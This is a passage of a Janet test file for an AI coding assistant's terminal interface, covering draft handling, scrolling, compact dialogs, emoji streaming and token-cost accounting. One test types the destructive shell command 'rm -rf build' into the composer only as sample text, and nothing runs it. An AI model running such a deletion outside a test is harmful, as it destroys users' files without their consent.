  (put model :turn-in-flight "t-1")
  (frame/update model (msg/key "c" :mod msg/mod-ctrl))
  (cancelled)
  (check (= "Stopped · ctrl+c again quits" (get-in model [:composer-status :text])) (get-in model [:composer-status :text]))
  (+= now 5)
  (frame/update model (msg/key :left))
  (check (not= "Stopped · ctrl+c again quits" (get-in model [:composer-status :text])) "the hint goes with the guard")
  (put model :turn-in-flight "t-2")
  (cancelled)
  (check (not (string/find "Stopped" (get-in model [:composer-status :text] ""))) "stopped otherwise (Esc): the transcript says so, not the composer too")
  (exit-guard/set-clock! nil))

(deftest "a paste marker wraps whole, never [Paste on one row and #1] on the next"
  (def e (editor/make-editor :width 32))
  (editor/insert e "count these lines: see [Paste #1] ok")
  (check (deep= @["count these lines: see " "[Paste #1] ok"] (editor/visible-lines e)) (string/format "%q" (editor/visible-lines e)))
  (def plain (editor/make-editor :width 32))
  (editor/insert plain "count these lines: see [Paste in ok")
  (check (= "count these lines: see [Paste " (first (editor/visible-lines plain))) "text that is no marker wraps as ever"))

(deftest "an untitled session's header names it by its first prompt, as the sessions list does"
  (def model (m/make-model :session-id "s-fork"))
  (ig/apply-event (model :state) {"type" "turn.input_committed"
                                  "payload" {"content" [{"type" "text" "text" "Now reply with just: fork ok\nmore"}] "disposition" "started" "role" "user"}
                                  "metadata" {"turn_id" "t1" "occurred_at" "2026-01-01T10:00:00.000Z"}})
  (check (= "Now reply with just: fork ok" (paint/session-display-title model "")) (paint/session-display-title model "")))

(deftest "a session left scrolled up opens there again; one left at its end, at its end"
  (def model (m/make-model :session-id "s-a"))
  (frame/update model (msg/window-size 80 24))
  (defn replay []
    (for n 1 31
      (def turn (string "t" n))
      (frame/fold-event model {"type" "turn.input_committed" "session_id" (model :session-id)
                               "payload" {"content" [{"type" "text" "text" (string "ask " n)}] "disposition" "started" "role" "user"}
                               "metadata" {"turn_id" turn "log_position" (* 10 n) "occurred_at" "2026-01-01T10:00:00.000Z"}})
      (frame/fold-event model {"type" "turn.assistant_message_completed" "session_id" (model :session-id)
                               "payload" {"content" [{"type" "text" "text" (string "answer " n)}]}
                               "metadata" {"turn_id" turn "log_position" (inc (* 10 n)) "occurred_at" "2026-01-01T10:00:01.000Z"}}))
    (frame/render-state model))
  (replay)
  (frame/scroll-transcript model :page-up)
  (frame/scroll-transcript model :page-up)
  (def top (frame/transcript-top-position model))
  (check (and top (not (model :follow-bottom))) "scrolled up")
  (frame/switch-session model "s-b")
  (check (model :follow-bottom) "the other session opens at its end")
  (frame/switch-session model "s-a")
  (replay)
  (check (not (model :follow-bottom)) "back where it was read, not at the end")
  (check (= top (frame/transcript-top-position model)) (string "on the same block: " top " vs " (frame/transcript-top-position model)))
  (frame/scroll-transcript model :end)
  (frame/switch-session model "s-b")
  (frame/switch-session model "s-a")
  (replay)
  (check (model :follow-bottom) "left at its end: at its end"))

(deftest "a draft left at a quit comes back with its session in the next shell, its paste whole"
  (def path (string (os/getenv "HOME") "/drafts-test"))
  (prompt-stash/set-drafts-path! path)
  (def one (m/make-model :session-id "s-1"))
  (frame/update one (msg/window-size 80 24))
  (composer/attach-composer-paste one (string/join (seq [i :range [0 12]] (string "line " i)) "\n"))
  (editor/insert (one :editor) "kept draft 42")
  (def typed (editor/value (one :editor)))
  # Another session's draft, stashed by a switch, is kept too.
  (frame/switch-session one "s-2")
  (editor/insert (one :editor) "second")
  (check (prompt-stash/save-kept-drafts one "s-2") "the composer's draft is said kept")
  (check (os/stat path) "the drafts are written")
  (def two (m/make-model :session-id "s-1"))
  (frame/update two (msg/window-size 80 24))
  (check (prompt-stash/load-kept-drafts two "s-1") "the session's draft comes back")
  (check (= typed (editor/value (two :editor))) (string "as typed: " (editor/value (two :editor))))
  (check (= prompt-stash/kept-status (get-in two [:composer-status :text])) "and the composer says so")
  (check (string/find "line 11" (composer/expand-composer-pastes two (editor/value (two :editor)))) "the paste's lines too")
  (check (nil? (os/stat path)) "taken drafts leave the file")
  (frame/switch-session two "s-2")
  (check (= "second" (editor/value (two :editor))) "the other session's on its opening")
  (prompt-stash/save-kept-drafts two "s-2")
  (check (os/stat path) "a draft still in the composer at the next quit stays kept")
  (editor/reset (two :editor))
  (prompt-stash/save-kept-drafts two "s-2")
  (def left (json/decode (slurp path)))
  (check (and (nil? (left "s-2")) (left "s-1")) (string "an emptied composer keeps nothing, the stashed one stays: " (string/format "%j" (keys left))))
  (prompt-stash/set-drafts-path! nil))

(deftest "inside a long answer, a switch back and a resize keep the line at the top, not the answer's first"
  (def model (m/make-model :session-id "s-a"))
  (frame/update model (msg/window-size 80 24))
  (def long (string/join (seq [n :range [1 61]] (string "line " n)) "\n\n"))
  (defn replay []
    (frame/fold-event model {"type" "turn.input_committed" "session_id" (model :session-id)
                             "payload" {"content" [{"type" "text" "text" "numbers"}] "disposition" "started" "role" "user"}
                             "metadata" {"turn_id" "t1" "log_position" 10 "occurred_at" "2026-01-01T10:00:00.000Z"}})
    (frame/fold-event model {"type" "turn.assistant_message_completed" "session_id" (model :session-id)
                             "payload" {"message" {"content" long}}
                             "metadata" {"turn_id" "t1" "log_position" 11 "occurred_at" "2026-01-01T10:00:01.000Z"}})
    (frame/render-state model))
  (defn top-line []
    (def band (model :band))
    (def plains (band :plains))
    (find |(string/find "line " (string $)) (array/slice plains (min (length plains) (m/band-window-content-top band)))))
  (replay)
  (frame/scroll-transcript model :page-up)
  (frame/scroll-transcript model :page-up)
  (def before (top-line))
  (check (and before (not (string/find "line 1\b" before))) (string "scrolled inside the answer: " before))
  (frame/switch-session model "s-b")
  (frame/switch-session model "s-a")
  (replay)
  (check (= before (top-line)) (string "back on the same line: " before " vs " (top-line)))
  (frame/update model (msg/window-size 60 24))
  (check (= before (top-line)) (string "a resize keeps it too: " before " vs " (top-line))))

(deftest "scrolled up, a resize to a window tall enough to reach the end and back keeps the line the reader scrolled to"
  (def model (m/make-model :session-id "s-a"))
  (frame/update model (msg/window-size 80 24))
  (def long (string/join (seq [n :range [1 41]] (string "line " n)) "\n\n"))
  (frame/fold-event model {"type" "turn.input_committed" "session_id" "s-a"
                           "payload" {"content" [{"type" "text" "text" "numbers"}] "disposition" "started" "role" "user"}
                           "metadata" {"turn_id" "t1" "log_position" 10 "occurred_at" "2026-01-01T10:00:00.000Z"}})
  (frame/fold-event model {"type" "turn.assistant_message_completed" "session_id" "s-a"
                           "payload" {"message" {"content" long}}
                           "metadata" {"turn_id" "t1" "log_position" 11 "occurred_at" "2026-01-01T10:00:01.000Z"}})
  (frame/render-state model)
  (defn top-line []
    (def band (model :band))
    (def plains (band :plains))
    (find |(string/find "line " (string $)) (array/slice plains (min (length plains) (m/band-window-content-top band)))))
  (frame/scroll-transcript model :page-up)
  (def before (top-line))
  (frame/update model (msg/window-size 200 60))
  (def tall (top-line))
  (check (and before tall (not= before tall)) (string "the tall window's top is clamped to reach the end: " tall " over " before))
  (frame/update model (msg/window-size 80 24))
  (check (= before (top-line)) (string "back at 80x24 on the same line: " before " vs " (top-line)))
  (frame/scroll-transcript model :end)
  (frame/update model (msg/window-size 200 60))
  (frame/update model (msg/window-size 80 24))
  (check (model :follow-bottom) "a scroll to the end spends the place: the resize follows the end"))

(deftest "a turn's token count takes in what it wrote to the cache"
  (check (string/find "2.6k tokens" (ig/turn-worked-text @{:outcome "completed" :elapsed-ms 1000
                                                          :usage @{:input 4 :output 3 :cached 0 :cache-write 2545}}))
         (ig/turn-worked-text @{:outcome "completed" :elapsed-ms 1000 :usage @{:input 4 :output 3 :cached 0 :cache-write 2545}})))

(deftest "frame: a head move's replay keeps the session's spend; another session starts it over"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 80 24))
  (defn payload [p] (frame/update model @{:type :gateway-frame :frame {"payload" p}}) (frame/update model (msg/tick)))
  (var pos 0)
  (defn usage-ev [id input cost]
    (++ pos)
    {"type" "turn.usage"
     "payload" {"input-tokens" input "output-tokens" 10 "cost_known" true "cost_usd" cost
                "model" "m1" "provider" "mock"}
     "metadata" {"turn_id" id "occurred_at" "2026-01-01T10:00:00.000Z"
                 "event_id" (string "e" pos) "log_position" pos}})
  (defn turn-evs [id text input cost]
    [{"event" (ev "turn.started" {"model" "m1" "provider" "mock"} id)}
     {"event" (ev "turn.input_committed" {"content" [{"type" "text" "text" text}] "disposition" "started" "role" "user"} id)}
     {"event" (usage-ev id input cost)}
     {"event" (ev "turn.completed" {"rounds" 1} id)}])
  (def t1 (turn-evs "t1" "first prompt" 1000 0.05))
  (def t2 (turn-evs "t2" "second prompt" 3000 0.04))
  (defn cost [] (get-in model [:state :session-usage :cost]))
  (payload {"type" "session_stream_resumed" "replay_chunk_index" 0 "replay_chunk_final" true
            "accumulated_frames" [;t1 ;t2]})
  (check (< (math/abs (- (cost) 0.09)) 1e-9) (string "both rounds billed: " (cost)))
  # /tree 'Continue from this turn': the head moves back to t1 and the
  # chain replays without t2.
  (payload {"type" "session_resync_required"})
  (payload {"type" "session_stream_resumed" "replay_chunk_index" 0 "replay_chunk_final" true
            "accumulated_frames" t1})
  (check (< (math/abs (- (cost) 0.09)) 1e-9) (string "the spend does not go down: " (cost)))
  (check (= 1000 (get-in model [:state :context-usage :input])) "the occupancy is the head's round")
  # A plain replay of the same chain bills nothing twice.
  (payload {"type" "session_stream_resumed" "replay_chunk_index" 0 "replay_chunk_final" true
            "accumulated_frames" t1})
  (check (< (math/abs (- (cost) 0.09)) 1e-9) (string "a replay bills nothing twice: " (cost)))
  # A new round after the move adds to it.
  (payload {"type" "session_stream_event" "frame" {"event" (usage-ev "t3" 1500 0.02)}})
  (check (< (math/abs (- (cost) 0.11)) 1e-9) (string "a new round adds: " (cost)))
  (frame/switch-session model "s-2")
  (check (nil? (cost)) "another session starts the spend over"))

(deftest "frame: a streamed answer holds back half a flag until its other half arrives"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 80 24))
  (defn frame-of [payload] @{:type :gateway-frame :frame {"payload" payload}})
  (defn delta [text] (frame/update model (frame-of {"type" "item_delta" "turn_id" "tflag" "delta" {"type" "text" "text" text}})))
  (defn shown [] (frame/update model (msg/tick)) (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
  (def j "\U01F1EF")
  (def p "\U01F1F5")
  (frame/update model (frame-of {"type" "session_stream_event" "frame" {"event" (ev "turn.input_committed" {"content" "hi" "disposition" "started" "role" "user"} "tflag")}}))
  (frame/update model (frame-of {"type" "session_stream_event" "frame" {"event" (ev "turn.started" {"model" "m1" "provider" "mock"} "tflag")}}))
  (delta "flag ")
  (delta j)
  (def half (shown))
  (check (string/find "flag" half) "the text so far shows")
  (check (not (string/find j half)) (string "a lone regional indicator waits:\n" half))
  (delta p)
  (def whole (shown))
  (check (string/find (string j p) whole) (string "the whole flag paints once its other half arrives:\n" whole))
  (delta (string " and " j))
  (check (not (string/find (string "and " j) (shown))) "a third indicator, odd again, waits too")
  (delta "\U01F469\u200D")
  (check (not (string/find "\u200D" (shown))) "a trailing joiner waits for what it joins")
  (frame/update model (frame-of {"type" "session_stream_event" "frame"
                                 {"event" (ev "turn.assistant_message_completed" {"message" {"content" (string "flag " j p " and " j)}} "tflag")}}))
  (check (string/find (string "and " j) (shown)) "the completed message paints a genuinely lone indicator"))

(deftest "the exit's resume line never names a fork that was never kept"
  (def model (m/make-model :session-id "s-empty"))
  (frame/update model (msg/window-size 100 30))
  (put model :last-said "s-before")
  (check (= "s-before" (app/resume-target model "s-empty" nil)) "an empty session: the last one with turns")
  (check (= "s-empty" (app/resume-target model "s-empty" true)) "unless a draft waits there")
  (put model :standby-fork {"id" "s-fork" "parent_id" "s-parent"})
  (check (= "s-parent" (app/resume-target model "s-fork" nil)) "an unsent fork: the session it came from"))

(deftest "a short window's one-row composer counts the draft lines above the one it shows"
  (def model (m/make-model :session-id "s"))
  (frame/update model (msg/window-size 60 10))
  # The band's rows hold the transcript: the draft keeps to one row.
  (ig/ingest-submitted-prompt (model :state) (string/join (seq [i :range [0 14]] (string "earlier line " i)) "\n"))
    (frame/render-state model)
  (editor/insert (model :editor) (string/join (seq [i :range [0 10]] (string "row " i)) "\n"))
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/has-prefix? "  ↑9 row 9" $) rows) (string "the lines above counted in the indent: " (string/format "%q" rows)))
  (put (model :editor) :row 0) (put (model :editor) :col 0)
  (def top (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/has-prefix? "   > row 0" $) top) (string "the first line keeps its >: " (string/format "%q" top))))

(deftest "a window too short for a dialog's panel shows it in one row where the keys go, never the composer"
  (def model (m/make-model :session-id "s"))
  (frame/update model (msg/window-size 100 30))
  (dialog/open-picker-dialog model "Sessions" @[(dialog/picker-row :label "first session" :value 1)] nil :searchable true)
  (each [w h] [[40 5] [30 4]]
    (frame/update model (msg/window-size w h))
    (frame/update model (msg/key "z" :text "z"))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (check (find |(string/find (string "Sessions  " ((dialog/current model) :search)) $) rows)
           (string w "x" h ": the dialog and what was typed into it: " (string/format "%q" rows)))
    (check (not (find |(string/find ">" $) rows)) (string w "x" h ": no composer prompt: " (string/format "%q" rows))))
  (check (= "zz" ((dialog/current model) :search)) "the keys went to the dialog"))

(deftest "an 8-row window's dialog shows the row Enter takes, the keys giving way first"
  (def model (m/make-model :session-id "s"))
  (frame/update model (msg/window-size 100 30))
  (dialog/open-picker-dialog model "Sessions" @[(dialog/picker-row :label "first session" :value 1)
                                                (dialog/picker-row :label "second session" :value 2)]
                             nil :searchable true)
  (each [w h] [[50 8] [30 8]]
    (frame/update model (msg/window-size w h))
    (frame/update model (msg/key :home))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (check (find |(string/find "first session" $) rows)
           (string w "x" h ": the highlighted row shows: " (string/format "%q" rows)))
    (frame/update model (msg/key :down))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (check (find |(string/find "second session" $) rows)
           (string w "x" h ": Down shows the row it lands on: " (string/format "%q" rows)))))

(deftest "a 6-row window shows a docked list as a compact panel: its title and search, one row, the keys"
  (def model (m/make-model :session-id "s"))
  (array/push (get-in model [:state :tail-rows]) @{:kind :text :role "user" :text "hi" :text-rev 0})
  (put model :transcript-dirty true)
  (put model :session-title "Tea")
  (frame/update model (msg/window-size 100 30))
  (dialog/open-picker-dialog model "Sessions" @[(dialog/picker-row :label "first session" :value 1)
                                                (dialog/picker-row :label "second session" :value 2)]
                             nil :searchable true)
  (each w [50 60]
    (frame/update model (msg/window-size w 6))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (check (string/find "Tea" (rows 0)) (string w "x6: the header first: " (string/format "%q" rows)))
    (check (string/find "Sessions" (rows 1)) (string w "x6: the title right under it: " (string/format "%q" rows)))
    (check (string/find "› first session" (rows 2)) (string w "x6: the row Enter takes: " (string/format "%q" rows)))
    (check (string/find "esc  close" (rows 3)) (string w "x6: the keys: " (string/format "%q" rows))))
  (frame/update model (msg/key "s" :text "s"))
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (string/find "Sessions  s" (rows 1)) (string "a typed search follows the title: " (string/format "%q" rows)))
  (check (string/find "esc  clear search" (rows 3)) (string "and Esc says it clears it: " (string/format "%q" rows)))
  (check (= [(+ (string/find "Sessions  s" (rows 1)) (length "Sessions  s")) 1] (dialog/dialog-cursor model))
         (string/format "the caret past the search: %j" (dialog/dialog-cursor model)))
  (frame/update model (msg/key :escape))
  (frame/update model (msg/key :home))
  (frame/update model (msg/key :down))
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/find "› second session" $) rows) (string "Down shows the row it lands on: " (string/format "%q" rows)))
  (frame/update model (msg/window-size 60 5))
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/find "Sessions  second session" $) rows) (string "at 5 rows the one-row stub: " (string/format "%q" rows))))

(deftest "a dialog's one-row stub shows the end of a long field as it is typed, and Esc's word"
  (def model (m/make-model :session-id "s"))
  (frame/update model (msg/window-size 100 30))
  (def d (dialog/picker-dialog :title "Rename session" :input-label "Name"
                               :input "An extraordinarily long session name that keeps going past the"))
  (dialog/set-dialog model d)
  # (Four rows: at five a field has its compact panel.)
  (frame/update model (msg/window-size 40 4))
  (each c " XYZ" (frame/update model (msg/key (string/from-bytes c) :text (string/from-bytes c))))
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (def stub (find |(string/find "Rename session" $) rows))
  (check (and stub (string/find "XYZ" stub)) (string "what was typed shows: " (string/format "%q" rows)))
  (check (not (string/find "An extra" stub)) (string "never its start: " stub))
  (dialog/set-dialog model nil)
  # (Four rows: at five a list has its compact panel.)
  (frame/update model (msg/window-size 40 4))
  (dialog/open-picker-dialog model "Models" @[(dialog/picker-row :label "Claude Haiku" :value 1)] nil :searchable true)
  (each c "haiku" (frame/update model (msg/key (string/from-bytes c) :text (string/from-bytes c))))
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  # At 40 columns the row Enter takes holds the room Esc's word would want.
  (check (find |(string/find "Models  haiku → Claude Haiku" $) rows)
         (string "a typed search: the row Enter takes: " (string/format "%q" rows)))
  (frame/update model (msg/window-size 64 4))
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(and (string/find "Models  haiku → Claude Haiku" $) (string/find "esc clear search" $)) rows)
         (string "a typed search: Esc clears it, and the stub says so: " (string/format "%q" rows)))
  (frame/update model (msg/window-size 40 4))
  (frame/update model (msg/key :escape))
  (check (dialog/current model) "one Esc leaves the dialog open")
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/find "esc close" $) rows) (string "then Esc closes: " (string/format "%q" rows))))

(deftest "a dialog's one-row stub says what Esc does as its footer would: back to the list it came from"
  (def model (m/make-model :session-id "s"))
  (frame/update model (msg/window-size 80 4))
  (dialog/set-dialog model (dialog/picker-dialog :title "Rename session" :input-label "Name" :input "tea"
                                                 :hint "enter save  esc back"))
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (def stub (find |(string/find "Rename session" $) rows))
  (check (and stub (string/find "esc back" stub)) (string/format "%q" rows)))

(deftest "under NO_COLOR the prompt card's words are bold: the answer under it is not"
  (def prompt (ig/make-row {:kind :text :role "user" :text "Reply about tea."}))
  (def answer (ig/make-row {:kind :text :role "assistant" :text "Tea is a warm drink."}))
  (defn painted [row] (string/join ((lay/llines-rows (lay/row-llines row 60) 60) 0) "\n"))
  (defn bold? [s] (peg/find ~(* "\e[" (any (* (some :d) ";")) "1" (+ "m" ";")) s))
  (check (bold? (painted prompt)) (string/format "%q" (painted prompt)))
  (check (not (bold? (painted answer))) (string/format "%q" (painted answer)))
  (theme/set-color-profile! :truecolor)
  (check (not (bold? (painted prompt))) (string "with colour its ground marks it, no bold: " (string/format "%q" (painted prompt))))
  (theme/set-color-profile! :none))

(deftest "a short window's one-row composer counts the draft lines below the one it shows at its right end"
  (each [w h] [[40 8] [33 8] [33 10] [60 13]]
    (def model (m/make-model :session-id "s"))
    (frame/update model (msg/window-size w h))
    # The band's rows hold the transcript: the draft keeps to one row.
    (ig/ingest-submitted-prompt (model :state) (string/join (seq [i :range [0 14]] (string "earlier line " i)) "\n"))
    (frame/render-state model)
    (editor/insert (model :editor) "first line\nsecond line\nthird line rm -rf build")
    (put (model :editor) :row 0) (put (model :editor) :col 0)
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (def row (find |(string/has-prefix? "   > first line" $) rows))
    (check (and row (string/has-suffix? "↓2" (string/trimr row))) (string/format "%dx%d: the two lines below counted: %q" w h rows))
    (put (model :editor) :row 1)
    (def mid (find |(string/find "second line" $) (map mouse/plain-frame-row (frame/compose-frame model))))
    (check (and mid (string/find "↑1" mid) (string/has-suffix? "↓1" (string/trimr mid))) (string/format "%dx%d: one above, one below: %q" w h mid))
    (put (model :editor) :row 2)
    (def end (find |(string/find "third line" $) (map mouse/plain-frame-row (frame/compose-frame model))))
    (check (and end (not (string/find "↓" end))) (string/format "%dx%d: none below the last line: %q" w h end))))

(deftest "markdown: a narrow table's records never split a label letter by letter, and a value breaks after its dash"
  (def src (string "| Name | Region | Owner | Status | Notes | Updated |\n|---|---|---|---|---|---|\n"
                   "| alpha-service | us-east | platform-team | degraded | queue backlog growing since Tuesday | 2026-12-15 |\n"
                   "| beta-worker | eu-west | data-team | ok | none | 2026-12-14 |"))
  (each w [14 16 17 20 22 24 26 30]
    (def texts (map |($ :text) (md/markdown-llines src :width w)))
    (def shown (string/join texts "\n"))
    (each label ["Name" "Region" "Owner" "Status" "Notes" "Updated"]
      (check (find |(string/has-prefix? (string " " label) $) texts) (string w ": " label " whole on its row:\n" shown)))
    (each cut ["data-tea" "beta-wor" "alpha-se" "alpha-servic"]
      (check (not (find |(string/has-suffix? cut $) texts)) (string w ": no " cut "|:\n" shown)))
    (check (all |(<= (uitext/display-width $) w) texts) (string w ": no line past the width"))))

(deftest "a fold's markers say less on a narrow window, never a cut bracket or a lone 'lines'"
  (each [w omitted above] [[60 "[+72 lines omitted]" "↑ 80 lines above"] [16 "[+72 lines]" "↑ 80 lines"] [9 "[+72]" "↑ 80"]]
    (def o (string/trim (mouse/plain-frame-row ((m/omitted-row 72 false w) 0))))
    (check (= omitted o) (string/format "%d: %q" w o))
    (def h (string/trim (mouse/plain-frame-row ((m/hidden-row 80 w) 0))))
    (check (= above h) (string/format "%d: %q" w h))))

(deftest "a docked list on a window under 14 rows keeps no blank row over its keys"
  (def model (m/make-model :session-id "s"))
  (array/push (get-in model [:state :tail-rows]) @{:kind :text :role "user" :text "hi" :text-rev 0})
  (put model :transcript-dirty true)
  (frame/update model (msg/window-size 100 30))
  (dialog/open-picker-dialog model "Sessions" @[(dialog/picker-row :label "first session" :value 1)
                                                (dialog/picker-row :label "second session" :value 2)]
                             nil :searchable true)
  (each h [10 12]
    (frame/update model (msg/window-size 40 h))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (def last-row (find-index |(string/find "second session" $) rows))
    (check (and last-row (string/find "esc  close" (get rows (inc last-row) "")))
           (string "40x" h ": the keys right under the list: " (string/format "%q" rows)))))

(deftest "a short docked dialog on a window under 14 rows keeps the header over the band"
  (def model (m/make-model :session-id "s"))
  (array/push (get-in model [:state :tail-rows]) @{:kind :text :role "user" :text "say hi" :text-rev 0})
  (array/push (get-in model [:state :tail-rows])
              @{:kind :text :role "assistant" :text-rev 0
                :text "Hi! I'm Nodecode, up and running in your session folder. What would you like to work on?"})
  (put model :transcript-dirty true)
  (put model :session-title "Tea")
  (frame/update model (msg/window-size 100 30))
  (dialog/open-picker-dialog model "Transcript view" @[(dialog/picker-row :label "Standard" :value 1)
                                                       (dialog/picker-row :label "Developer" :value 2)] nil)
  (each [w h] [[56 12] [56 13] [80 12] [40 12] [40 13] [30 10] [30 11]]
    (frame/update model (msg/window-size w h))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (check (find |(= "Tea" (string/trim $)) (array/slice rows 0 2))
           (string/format "%dx%d: the header in the top rows: %q" w h rows))
    (check (find |(string/find "esc  close" $) rows) (string/format "%dx%d: the panel whole: %q" w h rows))))

(defn- type-into [model text]
  (each c text (frame/update model (msg/key (string/from-bytes c) :text (string/from-bytes c)))))

(deftest "a dialog's empty or no-match label wraps over the body's rows, an … where they run out"
  (def model (m/make-model :session-id "s"))
  (put model :session-title "Tea")
  (frame/update model (msg/window-size 30 12))
  (dialog/open-picker-dialog model "Shortcuts (4)" (seq [i :range [0 4]] (dialog/picker-row :label (string "row " i) :value i))
                             nil :searchable true)
  (frame/compose-frame model)
  (type-into model "zzqxjunk")
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/find "Nothing matches" $) rows) (string/format "%q" rows))
  (check (find |(string/find "“zzqxjunk”" $) rows) (string "the query whole, on the next row: " (string/format "%q" rows)))
  (dialog/set-dialog model nil)
  # Short of rows for all of it: the label cut with its mark.
  (frame/update model (msg/window-size 30 6))
  (dialog/open-picker-dialog model "Account" @[] nil :empty-label "Not signed in to nodecode: /login signs in")
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/find "Not signed in to" $) rows) (string "its start: " (string/format "%q" rows)))
  (check (find |(string/has-suffix? "…" (string/trimr $)) rows) (string "the cut is marked: " (string/format "%q" rows)))
  (dialog/set-dialog model nil)
  # Too short for a panel, the one-row stub says the list is empty.
  (frame/update model (msg/window-size 50 4))
  (dialog/open-picker-dialog model "Sessions" @[] nil :empty-label "No sessions yet")
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/find "Sessions  No sessions yet" $) rows) (string "the stub: " (string/format "%q" rows)))
  (dialog/set-dialog model nil))

(deftest "a dialog's search wider than its row shows its end, the caret kept in view"
  (def model (m/make-model :session-id "s"))
  (put model :session-title "Tea")
  (frame/update model (msg/window-size 30 12))
  (dialog/open-picker-dialog model "Shortcuts (2)" @[(dialog/picker-row :label "first" :value 1)
                                                     (dialog/picker-row :label "second" :value 2)]
                             nil :searchable true)
  (frame/compose-frame model)
  (type-into model "Run sleep 2 then say done XYZ")
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (def at (find-index |(string/find "done XYZ" $) rows))
  (check at (string "the end of what was typed shows: " (string/format "%q" rows)))
  (check (and at (string/find "…" (rows at))) (string "an … says the start went: " (string/format "%q" rows)))
  (def [x y] (dialog/dialog-cursor model))
  (check (and at (= y at) (= x (theme/text-display-width (string/slice (rows at) 0 (+ (string/find "XYZ" (rows at)) 3))))) (string/format "the caret past XYZ: %j" [x y]))
  (frame/update model (msg/key :home))
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/find "Run sleep" $) rows) (string "Home shows the start again: " (string/format "%q" rows)))
  (dialog/set-dialog model nil))

(deftest "a 6-row window shows a list with a summary or a tab strip as the compact panel"
  (def model (m/make-model :session-id "s"))
  (array/push (get-in model [:state :tail-rows]) @{:kind :text :role "user" :text "hi" :text-rev 0})
  (put model :transcript-dirty true)
  (put model :session-title "Tea")
  (frame/update model (msg/window-size 60 6))
  (dialog/open-picker-dialog model "Context" @[(dialog/picker-row :label "standing prompt" :detail "1.2k" :value 1)
                                               (dialog/picker-row :label "tools" :value 2)]
                             nil :summary-rows @[[(lay/seg :text "12k of 200k tokens" :tone :muted)]])
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (string/find "Context" (rows 1)) (string "the title under the header: " (string/format "%q" rows)))
  (check (string/find "› standing prompt" (rows 2)) (string "the row Enter takes: " (string/format "%q" rows)))
  (check (string/find "esc  close" (rows 3)) (string "the keys: " (string/format "%q" rows)))
  (dialog/set-dialog model nil)
  (frame/update model (msg/window-size 50 6))
  (def d (dialog/open-picker-dialog model "" @[(dialog/picker-row :label "say hi" :value 1)
                                               (dialog/picker-row :label "other" :value 2)]
                                    nil :searchable true))
  (dialog/register-picker-tabs d [@{:label "This folder"} @{:label "All"}])
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (string/find "This folder" (rows 1)) (string "an untitled tabbed list names its tab: " (string/format "%q" rows)))
  (check (string/find "› say hi" (rows 2)) (string "the row Enter takes: " (string/format "%q" rows)))
  (check (string/find "esc  close" (rows 3)) (string "the keys: " (string/format "%q" rows)))
  (frame/update model (msg/key "o" :text "o"))
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (string/find "This folder  o" (rows 1)) (string "a typed search follows it: " (string/format "%q" rows)))
  (check (= [(+ (string/find "This folder  o" (rows 1)) (length "This folder  o")) 1] (dialog/dialog-cursor model))
         (string/format "the caret past the search: %j" (dialog/dialog-cursor model)))
  (dialog/set-dialog model nil))

(deftest "layout: the worked line keeps to one row on a narrow window, shortening its lead rather than cutting its time"
  (put lay/scope :detail :standard)
  (defn texts [width &opt outcome]
    (def lines ((lay/row-display-block @{:kind :finish-divider :text ""
                                         :worked @{:outcome (or outcome "completed") :elapsed-ms 3100 :tools 1
                                                   :usage {:input 1500 :cached 8800 :output 20}}} :width width) :lines))
    (filter |(not (empty? $)) (map |(string/trim (lay/plain-frame-row $)) lines)))
  (check (deep= @["Worked for 3.1s"] (texts 30)) (string/format "30 columns: the time alone: %q" (texts 30)))
  (check (deep= @["Worked 3.1s"] (texts 15)) (string/format "15 columns: `for' goes, the time whole: %q" (texts 15)))
  (check (deep= @["Stopped 3.1s"] (texts 15 "cancelled")) (string/format "15 columns: `after' goes: %q" (texts 15 "cancelled")))
  (check (deep= @["Worked"] (texts 11)) (string/format "11 columns: the time goes, never cut in its digits: %q" (texts 11)))
  (def narrow (texts 6))
  (check (= 1 (length narrow)) (string/format "6 columns: one row: %q" narrow))
  (check (and (= 1 (length narrow)) (string/has-suffix? "…" (first narrow))) (string/format "only the bare word cut with its …: %q" narrow)))

(deftest "a short window keeps what is typed in a text dialog in view: the compact panel at 6 rows, the title giving way in the stub"
  (def model (m/make-model :session-id "s"))
  (array/push (get-in model [:state :tail-rows]) @{:kind :text :role "user" :text "hi" :text-rev 0})
  (put model :transcript-dirty true)
  (put model :session-title "Tea")
  (frame/update model (msg/window-size 100 30))
  (dialog/set-dialog model (dialog/picker-dialog :title "Rename session" :input-label "Name" :input "Markdown table data"))
  (each c "zz" (frame/update model (msg/key (string/from-bytes c) :text (string/from-bytes c))))
  (each w [24 30]
    (frame/update model (msg/window-size w 6))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (check (string/find "Rename session" (rows 1)) (string w "x6: the title: " (string/format "%q" rows)))
